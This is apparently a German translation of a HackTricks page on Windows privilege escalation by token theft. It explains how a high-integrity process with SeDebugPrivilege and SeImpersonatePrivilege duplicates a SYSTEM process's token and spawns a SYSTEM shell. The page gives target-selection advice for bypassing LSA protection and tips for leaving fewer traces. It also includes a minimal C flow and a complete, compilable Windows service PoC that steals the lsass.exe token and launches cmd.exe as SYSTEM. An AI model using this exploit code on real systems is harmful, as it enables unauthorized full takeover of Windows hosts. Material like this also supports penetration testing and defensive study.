# <span class="translation-source-anchor" id="sedebug--seimpersonate---copy-token"></span>SeDebug + SeImpersonate – Token kopieren

{{#include ../../banners/hacktricks-training.md}}

Diese Seite behandelt die Variante des **manuellen Token-Diebstahls** , bei der ein Kontext mit **hoher Integrität** , der bereits über **`SeDebugPrivilege`** und **`SeImpersonatePrivilege`** verfügt, einen geeigneten **SYSTEM** -Prozess öffnet, **dessen Token dupliziert** und mit diesem Token einen **neuen Prozess startet** .

Wenn du nur schnell eine `SYSTEM`-Shell aus einem privilegierten Admin-Prozess benötigst, sieh dir auch Folgendes an:

{{#ref}}
seimpersonate-from-high-to-system.md
{{#endref}}

Wenn du **keinen** Zugriff über einen Prozess-Handle hast, aber über **`SeImpersonatePrivilege`** verfügst, ist der Weg über **Named Pipes / Potato** normalerweise einfacher:

{{#ref}}
named-pipe-client-impersonation.md
{{#endref}}

{{#ref}}
roguepotato-and-printspoofer.md
{{#endref}}

## <span class="translation-source-anchor" id="quick-triage"></span>Schnelle Ersteinschätzung

Bevor du den Weg über das Kopieren des Tokens ausprobierst, vergewissere dich, dass sich der aktuelle Prozess bereits in einem geeigneten Kontext befindet:

```cmd
whoami /groups | findstr /i "high mandatory"
whoami /priv | findstr /i "SeDebugPrivilege SeImpersonatePrivilege"
```

Notes:

- Mit **`SeDebugPrivilege`** kannst du viele **nicht geschützte** SYSTEM-Prozesse öffnen, selbst wenn deren DACL dich normalerweise daran hindern würde.
- **`SeImpersonatePrivilege`** macht **`CreateProcessWithTokenW`** anschließend praktikabel.
- Wenn du über das Kopieren des Tokens nur ein schwaches oder gefiltertes SYSTEM-Token erhältst, stiehl es einfach aus einem **anderen SYSTEM-Prozess**.

## <span class="translation-source-anchor" id="pick-the-target-process-carefully"></span>Wähle den Zielprozess sorgfältig aus

Die Technik wird oft anhand von **`lsass.exe`** demonstriert, unter modernen Windows-Versionen ist das jedoch häufig das **falsche Ziel**:

- Wenn **LSA Protection / RunAsPPL** aktiviert ist, ist **`lsass.exe`** geschützt, und ein normaler Admin-Prozess kann es selbst mit `SeDebugPrivilege` nicht öffnen.<sup>[[2]](#references)</sup>
- Bevorzuge **nicht durch PPL geschützte SYSTEM-Prozesse** wie **`winlogon.exe`**, **`wininit.exe`**, **`services.exe`** oder eine frühe Instanz von **`svchost.exe`** .
- **Geschützte Prozesse** und einige spezielle Prozesse wie **`System`** oder **`csrss.exe`** sind für diese Technik keine realistischen Ziele im Benutzermodus.
- Führe **Process Hacker / Process Explorer** mit erhöhten Rechten aus, um vor dem Duplizieren zu prüfen, ob das Ziel-Token tatsächlich über die gewünschten Privilegien verfügt.

## <span class="translation-source-anchor" id="api-details-that-matter-in-practice"></span>API-Details, die in der Praxis wichtig sind

Viele öffentliche PoCs fordern **`PROCESS_ALL_ACCESS`** und **`TOKEN_ALL_ACCESS`** an, was jedoch mehr Spuren hinterlässt als nötig. In der Praxis gilt:

- Öffne den Zielprozess nur mit den benötigten Rechten (üblicherweise **`PROCESS_QUERY_INFORMATION`** oder **`PROCESS_QUERY_LIMITED_INFORMATION`**).
- Öffne das Token mit den für die Prozesserstellung benötigten Rechten: **`TOKEN_QUERY | TOKEN_DUPLICATE | TOKEN_ASSIGN_PRIMARY`**.
- Verwende **`DuplicateTokenEx(..., TokenPrimary, ...)`** , um ein **primäres Token** zu erstellen; ein Impersonation-Token allein reicht nicht aus, um einen neuen Prozess zu erstellen.
- Wenn **`CreateProcessWithTokenW`** mit **`1314`** fehlschlägt, wechsle zu **`CreateProcessAsUserW`**.
- Wenn du einen Prozess von einem **Dienst / einer Sitzung 0** aus startest, denke daran, dass **`CreateProcessWithTokenW`** den untergeordneten Prozess in der **Sitzung des Aufrufers** belässt. Wenn Sie eine sichtbare Desktop-Shell benötigen, verwenden Sie **`CreateProcessAsUserW`** und verschieben Sie das Token in die gewünschte Sitzung.<sup>[[1]](#references)</sup>

Ein minimaler moderner Ablauf sieht so aus:

```c
HANDLE hp = OpenProcess(PROCESS_QUERY_INFORMATION, FALSE, pid);
HANDLE hTok = NULL, hDup = NULL;
OpenProcessToken(hp, TOKEN_QUERY | TOKEN_DUPLICATE | TOKEN_ASSIGN_PRIMARY, &hTok);
DuplicateTokenEx(hTok, MAXIMUM_ALLOWED, NULL,
                 SecurityImpersonation, TokenPrimary, &hDup);
CreateProcessWithTokenW(hDup, LOGON_WITH_PROFILE,
                        L"C:\\Windows\\System32\\cmd.exe",
                        NULL, 0, NULL, NULL, &si, &pi);
```

## <span class="translation-source-anchor" id="full-service-poc"></span>PoC als vollständiger Dienst

Der folgende Code **nutzt die Berechtigungen `SeDebugPrivilege` und `SeImpersonatePrivilege`** , um das Token eines **als SYSTEM ausgeführten Prozesses** mit **allen Token-Berechtigungen** zu kopieren. In diesem Fall lässt sich der Code als **Windows-Dienst-Binärdatei** kompilieren und verwenden, um zu überprüfen, ob das Primitive funktioniert.<sup>[[3]](#references)</sup>

Der Hauptteil des **Codes, in dem die Rechteausweitung stattfindet** , befindet sich in der Funktion **`Exploit`** . In dieser Funktion ist zu sehen, dass nach **`lsass.exe`** gesucht, dessen **Token kopiert** und schließlich zum Starten einer neuen **`cmd.exe`** mit allen Berechtigungen des kopierten Tokens verwendet wird.

Auf modernen Hosts empfiehlt es sich oft, **`lsass.exe`** durch einen anderen **nicht durch PPL geschützten SYSTEM-Prozess** zu ersetzen, zum Beispiel **`winlogon.exe`**, **`wininit.exe`** oder **`services.exe`**.

Andere als SYSTEM ausgeführte Prozesse mit allen oder den meisten Token-Berechtigungen sind: **`services.exe`**, **`svchost.exe`** (einige der zuerst gestarteten Instanzen), **`wininit.exe`**, **`csrss.exe`**... Beachten Sie, dass Sie ein Token im Allgemeinen **nicht aus einem geschützten Prozess kopieren können**.

```c
// From https://cboard.cprogramming.com/windows-programming/106768-running-my-program-service.html
#include <windows.h>
#include <tlhelp32.h>
#include <tchar.h>
#pragma comment (lib, "advapi32")

TCHAR* serviceName = TEXT("TokenDanceSrv");
SERVICE_STATUS serviceStatus;
SERVICE_STATUS_HANDLE serviceStatusHandle = 0;
HANDLE stopServiceEvent = 0;

//This function will find the pid of a process by name
int FindTarget(const char *procname) {

	HANDLE hProcSnap;
	PROCESSENTRY32 pe32;
	int pid = 0;

	hProcSnap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
	if (INVALID_HANDLE_VALUE == hProcSnap) return 0;

	pe32.dwSize = sizeof(PROCESSENTRY32);

	if (!Process32First(hProcSnap, &pe32)) {
			CloseHandle(hProcSnap);
			return 0;
	}

	while (Process32Next(hProcSnap, &pe32)) {
			if (lstrcmpiA(procname, pe32.szExeFile) == 0) {
					pid = pe32.th32ProcessID;
					break;
			}
		}

	CloseHandle(hProcSnap);

	return pid;
}


int Exploit(void) {

    HANDLE hSystemToken, hSystemProcess;
	HANDLE dupSystemToken = NULL;
    HANDLE hProcess, hThread;
    STARTUPINFOA si;
    PROCESS_INFORMATION pi;
	int pid = 0;


    ZeroMemory(&si, sizeof(si));
    si.cb = sizeof(si);
    ZeroMemory(&pi, sizeof(pi));

	// open high privileged process
	if ( pid = FindTarget("lsass.exe") )
		hSystemProcess = OpenProcess(PROCESS_QUERY_INFORMATION, FALSE, pid);
	else
		return -1;

	// extract high privileged token
    if (!OpenProcessToken(hSystemProcess, TOKEN_ALL_ACCESS, &hSystemToken)) {
        CloseHandle(hSystemProcess);
        return -1;
    }

	// make a copy of a token
	DuplicateTokenEx(hSystemToken, TOKEN_ALL_ACCESS, NULL, SecurityImpersonation, TokenPrimary, &dupSystemToken);

	// and spawn a new process with higher privs
    CreateProcessAsUserA(dupSystemToken, "C:\\windows\\system32\\cmd.exe",
						NULL, NULL, NULL, TRUE, 0, NULL, NULL, &si, &pi);

    return 0;
}


void WINAPI ServiceControlHandler( DWORD controlCode ) {
	switch ( controlCode ) {
		case SERVICE_CONTROL_SHUTDOWN:
		case SERVICE_CONTROL_STOP:
			serviceStatus.dwCurrentState = SERVICE_STOP_PENDING;
			SetServiceStatus( serviceStatusHandle, &serviceStatus );

			SetEvent( stopServiceEvent );
			return;

		case SERVICE_CONTROL_PAUSE:
			break;

		case SERVICE_CONTROL_CONTINUE:
			break;

		case SERVICE_CONTROL_INTERROGATE:
			break;

		default:
			break;
	}
	SetServiceStatus( serviceStatusHandle, &serviceStatus );
}

void WINAPI ServiceMain( DWORD argc, TCHAR* argv[] ) {
	// initialise service status
	serviceStatus.dwServiceType = SERVICE_WIN32;
	serviceStatus.dwCurrentState = SERVICE_STOPPED;
	serviceStatus.dwControlsAccepted = 0;
	serviceStatus.dwWin32ExitCode = NO_ERROR;
	serviceStatus.dwServiceSpecificExitCode = NO_ERROR;
	serviceStatus.dwCheckPoint = 0;
	serviceStatus.dwWaitHint = 0;

	serviceStatusHandle = RegisterServiceCtrlHandler( serviceName, ServiceControlHandler );

	if ( serviceStatusHandle ) {
		// service is starting
		serviceStatus.dwCurrentState = SERVICE_START_PENDING;
		SetServiceStatus( serviceStatusHandle, &serviceStatus );

		// do initialisation here
		stopServiceEvent = CreateEvent( 0, FALSE, FALSE, 0 );

		// running
		serviceStatus.dwControlsAccepted |= (SERVICE_ACCEPT_STOP | SERVICE_ACCEPT_SHUTDOWN);
		serviceStatus.dwCurrentState = SERVICE_RUNNING;
		SetServiceStatus( serviceStatusHandle, &serviceStatus );

		Exploit();
		WaitForSingleObject( stopServiceEvent, -1 );

		// service was stopped
		serviceStatus.dwCurrentState = SERVICE_STOP_PENDING;
		SetServiceStatus( serviceStatusHandle, &serviceStatus );

		// do cleanup here
		CloseHandle( stopServiceEvent );
		stopServiceEvent = 0;

		// service is now stopped
		serviceStatus.dwControlsAccepted &= ~(SERVICE_ACCEPT_STOP | SERVICE_ACCEPT_SHUTDOWN);
		serviceStatus.dwCurrentState = SERVICE_STOPPED;
		SetServiceStatus( serviceStatusHandle, &serviceStatus );
	}
}


void InstallService() {
	SC_HANDLE serviceControlManager = OpenSCManager( 0, 0, SC_MANAGER_CREATE_SERVICE );

	if ( serviceControlManager ) {
		TCHAR path[ _MAX_PATH + 1 ];
		if ( GetModuleFileName( 0, path, sizeof(path)/sizeof(path[0]) ) > 0 ) {
			SC_HANDLE service = CreateService( serviceControlManager,
							serviceName, serviceName,
							SERVICE_ALL_ACCESS, SERVICE_WIN32_OWN_PROCESS,
							SERVICE_AUTO_START, SERVICE_ERROR_IGNORE, path,
							0, 0, 0, 0, 0 );
			if ( service )
				CloseServiceHandle( service );
		}
		CloseServiceHandle( serviceControlManager );
	}
}

void UninstallService() {
	SC_HANDLE serviceControlManager = OpenSCManager( 0, 0, SC_MANAGER_CONNECT );

	if ( serviceControlManager ) {
		SC_HANDLE service = OpenService( serviceControlManager,
			serviceName, SERVICE_QUERY_STATUS | DELETE );
		if ( service ) {
			SERVICE_STATUS serviceStatus;
			if ( QueryServiceStatus( service, &serviceStatus ) ) {
				if ( serviceStatus.dwCurrentState == SERVICE_STOPPED )
					DeleteService( service );
			}
			CloseServiceHandle( service );
		}
		CloseServiceHandle( serviceControlManager );
	}
}

int _tmain( int argc, TCHAR* argv[] )
{
	if ( argc > 1 && lstrcmpi( argv[1], TEXT("install") ) == 0 ) {
		InstallService();
	}
	else if ( argc > 1 && lstrcmpi( argv[1], TEXT("uninstall") ) == 0 ) {
		UninstallService();
	}
	else  {
		SERVICE_TABLE_ENTRY serviceTable[] = {
			{ serviceName, ServiceMain },
			{ 0, 0 }
		};

		StartServiceCtrlDispatcher( serviceTable );
	}

	return 0;
}
```

## <span class="translation-source-anchor" id="references"></span>Quellen

- [1] [Funktion CreateProcessWithTokenW (Microsoft Learn)](https://learn.microsoft.com/en-us/windows/win32/api/winbase/nf-winbase-createprocesswithtokenw)
- [2] [Zusätzlichen LSA-Schutz konfigurieren (Microsoft Learn)](https://learn.microsoft.com/en-us/windows-server/security/credentials-protection-and-management/configuring-additional-lsa-protection)
- [3] [Mein Programm als Dienst ausführen (cboard.cprogramming.com) – Gerüst eines Windows-Dienstes, das vom PoC verwendet wird](https://cboard.cprogramming.com/windows-programming/106768-running-my-program-service.html)

{{#include ../../banners/hacktricks-training.md}}
